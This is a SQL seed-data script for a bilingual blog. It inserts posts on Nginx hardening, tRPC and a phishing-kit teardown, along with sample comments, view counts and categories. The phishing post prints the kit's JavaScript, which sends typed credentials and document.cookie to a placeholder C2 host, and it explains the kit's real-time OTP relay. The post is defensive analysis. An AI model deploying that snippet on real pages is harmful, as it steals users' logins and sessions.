-- =============================================================================
-- Seed data: 3 bài mẫu song ngữ + comment + views cho dashboard.
-- Chạy sau 0001/0002/0003. Idempotent (chạy lại không lỗi).
-- =============================================================================

insert into public.posts (
  id, slug, title_vi, title_en, excerpt_vi, excerpt_en,
  content_vi, content_en, cover_image_url, tags, status, published_at
) values (
  '11111111-1111-4111-8111-111111111111',
  'hardening-nginx-production',
  'Siết bảo mật Nginx cho production',
  'Hardening Nginx for production',
  'Một checklist thực tế để biến Nginx từ reverse proxy mặc định thành lớp phòng thủ đầu tiên: TLS, headers, rate limit và logging.',
  'A practical checklist to turn a default Nginx reverse proxy into a real first line of defense: TLS, headers, rate limiting and logging.',
  $md$## Vì sao phải siết Nginx?

Nginx thường được cài lên, đứng trước ứng dụng, rồi… để nguyên cấu hình mặc định. Nhưng chính nó là nơi đầu tiên nhận request từ internet: TLS kết thúc ở đây, header được thêm ở đây, và mọi bot quét port cũng gõ cửa ở đây.

Bài này là checklist mình dùng cho các server cá nhân, gom từ những lần bị quét, bị spam và vài lần tự làm sập production của chính mình.

## TLS và HSTS

Chỉ cho phép TLS 1.2+, tắt cipher yếu, và bật HSTS sau khi đã chắc chắn HTTPS hoạt động ổn định:

```nginx
server {
    listen 443 ssl http2;
    server_name example.com;

    ssl_protocols TLSv1.2 TLSv1.3;
    ssl_prefer_server_ciphers off;
    ssl_session_cache shared:SSL:10m;
    ssl_session_timeout 1d;
    ssl_session_tickets off;

    add_header Strict-Transport-Security "max-age=63072000; includeSubDomains; preload" always;
}
```

Bật HSTS là cam kết một chiều. Nếu domain còn subdomain chạy HTTP, đừng vội thêm `includeSubDomains`.

## Security headers

Mặc định Nginx không thêm header bảo mật nào. Bổ sung tối thiểu:

```nginx
add_header X-Content-Type-Options "nosniff" always;
add_header X-Frame-Options "DENY" always;
add_header Referrer-Policy "strict-origin-when-cross-origin" always;
add_header Permissions-Policy "camera=(), microphone=(), geolocation=()" always;
```

Với site có CSP riêng, nhớ dùng `add_header ... always` để header vẫn xuất hiện trên response lỗi 4xx/5xx.

## Rate limiting

`limit_req` là thứ rẻ nhất để giảm spam và brute force:

```nginx
http {
    limit_req_zone $binary_remote_addr zone=api:10m rate=10r/s;
    limit_conn_zone $binary_remote_addr zone=conn:10m;

    server {
        location /api/ {
            limit_req zone=api burst=20 nodelay;
            limit_conn conn 20;
        }
    }
}
```

Đừng đặt rate quá thấp cho toàn site — CDN, crawler và người dùng chung NAT sẽ ăn đòn trước kẻ tấn công.

## Logging

Log mặc định thiếu thời gian xử lý và trạng thái upstream:

```nginx
log_format main_ext '$remote_addr - $remote_user [$time_local] "$request" '
                    '$status $body_bytes_sent "$http_referer" '
                    '"$http_user_agent" rt=$request_time urt=$upstream_response_time';

access_log /var/log/nginx/access.log main_ext;
error_log  /var/log/nginx/error.log warn;
```

## Checklist nhanh

- TLS 1.2+ và HSTS (sau khi đã ổn định)
- Security headers ở mọi response, kể cả lỗi
- Rate limit + connection limit cho endpoint nhạy cảm
- Giới hạn `client_max_body_size`
- Ẩn version: `server_tokens off;`
- Log có thời gian xử lý để debug và phát hiện bất thường
- Cập nhật Nginx định kỳ — đừng để bản cài từ 2 năm trước

Không có cấu hình nào thay thế được việc biết hệ thống của mình đang chạy gì. Siết Nginx chỉ là lớp đầu tiên trong một chuỗi dài.
$md$,
  $md$## Why harden Nginx?

Nginx usually gets installed, placed in front of an app, and left at its defaults. But it is the first thing that sees traffic from the internet: TLS terminates here, headers are added here, and every port scanner knocks here first.

This is the checklist I use for my own servers, collected from being scanned, spammed, and from a few times I took my own production down.

## TLS and HSTS

Only allow TLS 1.2+, drop weak ciphers, and enable HSTS once HTTPS is proven stable:

```nginx
server {
    listen 443 ssl http2;
    server_name example.com;

    ssl_protocols TLSv1.2 TLSv1.3;
    ssl_prefer_server_ciphers off;
    ssl_session_cache shared:SSL:10m;
    ssl_session_timeout 1d;
    ssl_session_tickets off;

    add_header Strict-Transport-Security "max-age=63072000; includeSubDomains; preload" always;
}
```

HSTS is a one-way commitment. If any subdomain still speaks HTTP, hold off on `includeSubDomains`.

## Security headers

Nginx adds no security headers by default. Start with a minimal set:

```nginx
add_header X-Content-Type-Options "nosniff" always;
add_header X-Frame-Options "DENY" always;
add_header Referrer-Policy "strict-origin-when-cross-origin" always;
add_header Permissions-Policy "camera=(), microphone=(), geolocation=()" always;
```

If the site sets its own CSP, remember `add_header ... always` so the header is still present on 4xx/5xx responses.

## Rate limiting

`limit_req` is the cheapest way to cut spam and brute force:

```nginx
http {
    limit_req_zone $binary_remote_addr zone=api:10m rate=10r/s;
    limit_conn_zone $binary_remote_addr zone=conn:10m;

    server {
        location /api/ {
            limit_req zone=api burst=20 nodelay;
            limit_conn conn 20;
        }
    }
}
```

Don't set the rate too low site-wide — CDNs, crawlers and users behind a shared NAT will feel it before an attacker does.

## Logging

Default logs are missing request timing and upstream status:

```nginx
log_format main_ext '$remote_addr - $remote_user [$time_local] "$request" '
                    '$status $body_bytes_sent "$http_referer" '
                    '"$http_user_agent" rt=$request_time urt=$upstream_response_time';

access_log /var/log/nginx/access.log main_ext;
error_log  /var/log/nginx/error.log warn;
```

## Quick checklist

- TLS 1.2+ and HSTS (once stable)
- Security headers on every response, including errors
- Rate limit + connection limit for sensitive endpoints
- Cap `client_max_body_size`
- Hide the version: `server_tokens off;`
- Log request timing for debugging and anomaly detection
- Keep Nginx updated — don't run a two-year-old build

No config replaces knowing what your system actually runs. Hardening Nginx is only the first layer in a much longer chain.
$md$,
  '/covers/nginx.svg',
  array['nginx', 'security', 'infrastructure'],
  'published',
  '2026-12-08T09:00:00Z'
)
on conflict do nothing;

insert into public.posts (
  id, slug, title_vi, title_en, excerpt_vi, excerpt_en,
  content_vi, content_en, cover_image_url, tags, status, published_at
) values (
  '22222222-2222-4222-8222-222222222222',
  'reverse-engineering-phishing-kit',
  'Mổ xẻ một bộ kit phishing',
  'Reverse-engineering a phishing kit',
  'Phân tích tĩnh một kit phishing bán trên Telegram: cách nó đánh cắp session, lách 2FA và những dấu vết để nhận diện.',
  'A static analysis of a phishing kit sold on Telegram: how it steals sessions, bypasses 2FA, and the traces that give it away.',
  $md$## Bối cảnh

Một người bạn nhận được tin nhắn "tài khoản của bạn có đăng nhập lạ" kèm link. Link mở ra trang đăng nhập giống hệt một dịch vụ phổ biến. Mình xin được bộ file phía sau và bắt đầu phân tích tĩnh — không chạy mã, chỉ đọc.

![Luồng hoạt động của kit phishing: nạn nhân → trang giả → C2 → đánh cắp session](/covers/phishing-flow.svg)

## Cấu trúc kit

Sau khi giải nén, thư mục trông như một project web bình thường:

```text
kit/
├── index.php          # trang đăng nhập giả
├── assets/app.js      # gửi form về endpoint của kẻ tấn công
├── inc/config.php     # chứa token Telegram bot + chat_id
└── gate.php           # chặn crawler / IP quét
```

Ngay trong `config.php`, token bot Telegram và `chat_id` nằm trần. Đây là điểm yếu chí mạng của nhiều kit giá rẻ: chúng chạy trên hạ tầng của chính người bán, nên mọi nạn nhân dùng chung một kênh exfiltration.

## Đánh cắp session

Phần thú vị nhất là cookie. Kit không chỉ gửi username/password — nó gửi cả cookie phiên nếu người dùng đã đăng nhập ở tab khác:

```javascript
const payload = {
  user: form.username.value,
  pass: form.password.value,
  cookies: document.cookie,
  ua: navigator.userAgent,
  ts: Date.now(),
};

fetch("https://<c2>/collect", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify(payload),
  keepalive: true,
});
```

Với cookie không đặt `HttpOnly`, chỉ một dòng `document.cookie` là đủ. Đây là lý do các cookie auth quan trọng phải luôn có `Secure`, `HttpOnly` và `SameSite`.

## Lách 2FA

Kit này không phá được 2FA — nó đánh vào thời điểm. Sau khi nạn nhân nhập OTP vào trang giả, mã được chuyển tiếp **ngay lập tức** tới trang thật cùng với username/password vừa thu được. Nếu kẻ tấn công đăng nhập trong vài giây, OTP vẫn còn hiệu lực.

Đây là lý do các hình thức chống phishing hiện đại (passkey, WebAuthn) quan trọng hơn việc chỉ thêm mã OTP.

## Dấu hiệu nhận diện

- Domain không khớp, hoặc đánh vần na ná (`login-example.com`)
- Trang đăng nhập không có dấu hiệu của origin thật (favicon, redirect flow)
- Form gửi request tới domain khác trong DevTools
- Không có lịch sử TLS lâu dài của domain
- Nội dung trang dùng font/asset tải từ nguồn lạ

## Kết luận

Kit không tinh vi. Cái nguy hiểm là tốc độ và sự phổ biến: giá vài chục đô, chạy được ngay, và đánh vào thói quen nhập OTP của người dùng.

Nếu bạn vận hành một dịch vụ, hãy giả định người dùng sẽ bị dụ. Cookie chặt, kiểm tra origin, rate limit và phát hiện hành vi bất thường là những thứ có tác dụng thật.
$md$,
  $md$## Background

A friend received a "suspicious login" message with a link. It opened a login page that looked exactly like a popular service. I got the files behind it and started static analysis — no execution, just reading.

![How the phishing kit works: victim → fake page → C2 → session theft](/covers/phishing-flow.svg)

## Kit structure

After unpacking, the folder looked like an ordinary web project:

```text
kit/
├── index.php          # fake login page
├── assets/app.js      # posts the form to the attacker's endpoint
├── inc/config.php     # Telegram bot token + chat_id
└── gate.php           # blocks crawlers / scanning IPs
```

`config.php` contained a Telegram bot token and `chat_id` in plaintext. That is the weak point of many cheap kits: they run on the seller's own infrastructure, so every victim funnels through the same exfiltration channel.

## Session theft

The interesting part is the cookie handling. The kit doesn't just send username/password — it also sends the session cookie if the user is already logged in elsewhere:

```javascript
const payload = {
  user: form.username.value,
  pass: form.password.value,
  cookies: document.cookie,
  ua: navigator.userAgent,
  ts: Date.now(),
};

fetch("https://<c2>/collect", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify(payload),
  keepalive: true,
});
```

With cookies missing `HttpOnly`, one `document.cookie` line is enough. That's why auth cookies must always carry `Secure`, `HttpOnly` and `SameSite`.

## Bypassing 2FA

This kit doesn't break 2FA — it attacks timing. After the victim enters the OTP on the fake page, the code is forwarded **immediately** to the real site together with the captured credentials. If the attacker logs in within seconds, the OTP is still valid.

That's why modern anti-phishing controls (passkeys, WebAuthn) matter more than adding another OTP step.

## Red flags

- A domain that doesn't match, or is a lookalike (`login-example.com`)
- No real origin signals on the login page (favicon, redirect flow)
- Form posts to a foreign domain in DevTools
- Short TLS history for the domain
- Fonts/assets loaded from unrelated hosts

## Conclusion

The kit isn't sophisticated. What makes it dangerous is speed and availability: a few dozen dollars, ready to run, and it targets people's OTP habits.

If you run a service, assume users will get phished. Strict cookies, origin checks, rate limiting and anomaly detection are what actually help.
$md$,
  '/covers/phishing.svg',
  array['security', 'phishing', 'malware'],
  'published',
  '2026-12-05T09:00:00Z'
)
on conflict do nothing;

insert into public.posts (
  id, slug, title_vi, title_en, excerpt_vi, excerpt_en,
  content_vi, content_en, cover_image_url, tags, status, published_at
) values (
  '33333333-3333-4333-8333-333333333333',
  'type-safe-apis-trpc',
  'API type-safe với tRPC',
  'Type-safe APIs with tRPC',
  'Không còn "contract drift" giữa client và server: một ví dụ nhỏ về tRPC, zod và cách tổ chức router để giữ API an toàn.',
  'No more contract drift between client and server: a small tour of tRPC, zod, and how to structure routers so the API stays safe.',
  $md$## Vấn đề

Mọi API HTTP đều có một hợp đồng ngầm: client gửi gì, server trả gì. Khi hợp đồng đó chỉ tồn tại trong đầu người viết, nó sẽ lệch — sớm hay muộn.

tRPC đưa hợp đồng đó vào type system: client gọi procedure và biết ngay kiểu dữ liệu nhận về, còn server validate input ở runtime.

## Router tối thiểu

```ts
import { initTRPC } from "@trpc/server";
import { z } from "zod";

const t = initTRPC.create();

export const appRouter = t.router({
  postById: t.procedure
    .input(z.object({ id: z.string().uuid() }))
    .query(async ({ input }) => {
      return db.post.findUnique({ where: { id: input.id } });
    }),

  createPost: t.procedure
    .input(
      z.object({
        title: z.string().min(1).max(200),
        body: z.string().min(1),
      }),
    )
    .mutation(async ({ input }) => {
      return db.post.create({ data: input });
    }),
});

export type AppRouter = typeof appRouter;
```

Input schema **chính là** validation và type. Không có hai nơi để cập nhật.

## Phía client

```ts
const post = await trpc.postById.query({ id });
//    ^? kiểu trả về được suy ra từ router
```

Nếu server đổi shape trả về, client fail ở bước type-check thay vì crash lúc runtime.

## Vài lưu ý bảo mật

- Zod chỉ validate **shape**, không validate quyền. Mọi procedure vẫn phải kiểm tra auth/authorization.
- Không bao giờ trả nguyên record DB nếu trong đó có field nội bộ.
- Đặt rate limit ở tầng HTTP hoặc middleware, đừng tin client.
- Log lỗi validation nhưng đừng log toàn bộ payload (có thể chứa dữ liệu nhạy cảm).

```ts
const protectedProcedure = t.procedure.use(async ({ ctx, next }) => {
  if (!ctx.session) throw new TRPCError({ code: "UNAUTHORIZED" });
  return next({ ctx: { session: ctx.session } });
});
```

## Kết luận

tRPC không thay thế được tư duy bảo mật, nhưng nó loại bỏ một lớp lỗi rất phổ biến: gọi API sai shape, thiếu field, hoặc quên cập nhật client sau khi đổi server. Với dự án TypeScript, đây là một trong những khoản đầu tư đáng giá nhất.
$md$,
  $md$## The problem

Every HTTP API has an implicit contract: what the client sends and what the server returns. When that contract only exists in the author's head, it will drift — sooner or later.

tRPC puts the contract into the type system: the client calls a procedure and immediately knows the return type, while the server validates input at runtime.

## A minimal router

```ts
import { initTRPC } from "@trpc/server";
import { z } from "zod";

const t = initTRPC.create();

export const appRouter = t.router({
  postById: t.procedure
    .input(z.object({ id: z.string().uuid() }))
    .query(async ({ input }) => {
      return db.post.findUnique({ where: { id: input.id } });
    }),

  createPost: t.procedure
    .input(
      z.object({
        title: z.string().min(1).max(200),
        body: z.string().min(1),
      }),
    )
    .mutation(async ({ input }) => {
      return db.post.create({ data: input });
    }),
});

export type AppRouter = typeof appRouter;
```

The input schema **is** both validation and type. There is no second place to keep in sync.

## On the client

```ts
const post = await trpc.postById.query({ id });
//    ^? return type inferred from the router
```

If the server changes the response shape, the client fails at type-check time instead of crashing at runtime.

## A few security notes

- Zod validates **shape**, not permissions. Every procedure still needs auth/authorization checks.
- Never return a raw DB record when it contains internal fields.
- Rate limit at the HTTP or middleware layer; never trust the client.
- Log validation errors, but don't log entire payloads (they may contain sensitive data).

```ts
const protectedProcedure = t.procedure.use(async ({ ctx, next }) => {
  if (!ctx.session) throw new TRPCError({ code: "UNAUTHORIZED" });
  return next({ ctx: { session: ctx.session } });
});
```

## Conclusion

tRPC doesn't replace security thinking, but it removes a very common class of bugs: calling an API with the wrong shape, missing fields, or forgetting to update the client after a server change. On a TypeScript project, it's one of the best investments you can make.
$md$,
  '/covers/trpc.svg',
  array['typescript', 'trpc', 'api'],
  'published',
  '2026-12-01T09:00:00Z'
)
on conflict do nothing;

-- -----------------------------------------------------------------------------
-- Comments mẫu
-- -----------------------------------------------------------------------------
insert into public.comments
  (id, post_id, parent_id, user_id, author_name, body, is_author, status, created_at)
values
  (
    'aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaa1',
    '11111111-1111-4111-8111-111111111111',
    null, null, 'Minh',
    'Bài viết rất thực tế. Mình thêm luôn config này cho server cá nhân, đặc biệt phần log_format.',
    false, 'approved', '2026-12-08T10:15:00Z'
  ),
  (
    'aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaa2',
    '11111111-1111-4111-8111-111111111111',
    'aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaa1',
    null, 'Trung',
    'Cảm ơn Minh! Nhớ chỉnh limit_req theo traffic thực tế, đừng copy nguyên nhé.',
    true, 'approved', '2026-12-08T11:02:00Z'
  ),
  (
    'bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbb1',
    '22222222-2222-4222-8222-222222222222',
    null, null, 'Linh',
    'Phần cookie không HttpOnly đáng sợ thật. Mình sẽ kiểm tra lại toàn bộ cookie auth của project.',
    false, 'approved', '2026-12-05T13:40:00Z'
  ),
  (
    'cccccccc-cccc-4ccc-8ccc-ccccccccccc1',
    '33333333-3333-4333-8333-333333333333',
    null, null, 'Huy',
    'Bạn có dùng zod để validate input ở cả client không, hay chỉ ở server?',
    false, 'pending', '2026-12-09T02:20:00Z'
  )
on conflict do nothing;

insert into public.comment_contacts (comment_id, email)
values
  ('aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaa1', 'minh@example.com'),
  ('bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbb1', 'linh@example.com'),
  ('cccccccc-cccc-4ccc-8ccc-ccccccccccc1', 'huy@example.com')
on conflict do nothing;

-- -----------------------------------------------------------------------------
-- Views mẫu cho biểu đồ dashboard 14 ngày
-- -----------------------------------------------------------------------------
insert into public.post_views (post_id, view_date, locale, count)
select
  p.id,
  current_date - (day_offset),
  l.locale,
  greatest(0, 24 - day_offset * 2 + (case when p.slug = 'hardening-nginx-production' then 8 else 0 end))
from public.posts p
cross join generate_series(0, 13) as day_offset
cross join (values ('vi'), ('en')) as l(locale)
where p.slug in (
  'hardening-nginx-production',
  'reverse-engineering-phishing-kit',
  'type-safe-apis-trpc'
)
on conflict (post_id, view_date, locale) do nothing;

-- -----------------------------------------------------------------------------
-- Categories mẫu (optional dev data) — lồng nhau theo kiểu folder
-- -----------------------------------------------------------------------------
insert into public.categories
  (id, slug, name_vi, name_en, description_vi, description_en, parent_id, position)
values
  ('c0000000-0000-4000-8000-000000000001', 'security', 'Bảo mật', 'Security',
   'Lỗ hổng, tấn công và cách phòng thủ.', 'Vulnerabilities, attacks, and defense.',
   null, 0),
  ('c0000000-0000-4000-8000-000000000002', 'web-security', 'Bảo mật web', 'Web security',
   'OWASP, auth, TLS và bảo mật ứng dụng web.', 'OWASP, auth, TLS, and web app security.',
   'c0000000-0000-4000-8000-000000000001', 0),
  ('c0000000-0000-4000-8000-000000000003', 'malware-analysis', 'Phân tích mã độc', 'Malware analysis',
   'Mổ xẻ mã độc, phishing và kit tấn công.', 'Malware, phishing, and attack kit teardowns.',
   'c0000000-0000-4000-8000-000000000001', 1),
  ('c0000000-0000-4000-8000-000000000004', 'engineering', 'Kỹ thuật', 'Engineering',
   'Thiết kế hệ thống và code.', 'System design and code.',
   null, 1),
  ('c0000000-0000-4000-8000-000000000005', 'infrastructure', 'Hạ tầng', 'Infrastructure',
   'Server, mạng và vận hành.', 'Servers, networking, and operations.',
   'c0000000-0000-4000-8000-000000000004', 0),
  ('c0000000-0000-4000-8000-000000000006', 'backend', 'Backend', 'Backend',
   'API, database và độ tin cậy.', 'APIs, databases, and reliability.',
   'c0000000-0000-4000-8000-000000000004', 1),
  ('c0000000-0000-4000-8000-000000000007', 'frontend', 'Frontend', 'Frontend',
   'TypeScript, UI và trải nghiệm.', 'TypeScript, UI, and experience.',
   'c0000000-0000-4000-8000-000000000004', 2)
on conflict do nothing;

update public.posts p set category_id = c.id
from public.categories c
where c.slug = 'infrastructure'
  and p.slug = 'hardening-nginx-production'
  and p.category_id is null;

update public.posts p set category_id = c.id
from public.categories c
where c.slug = 'malware-analysis'
  and p.slug = 'reverse-engineering-phishing-kit'
  and p.category_id is null;

update public.posts p set category_id = c.id
from public.categories c
where c.slug = 'backend'
  and p.slug = 'type-safe-apis-trpc'
  and p.category_id is null;
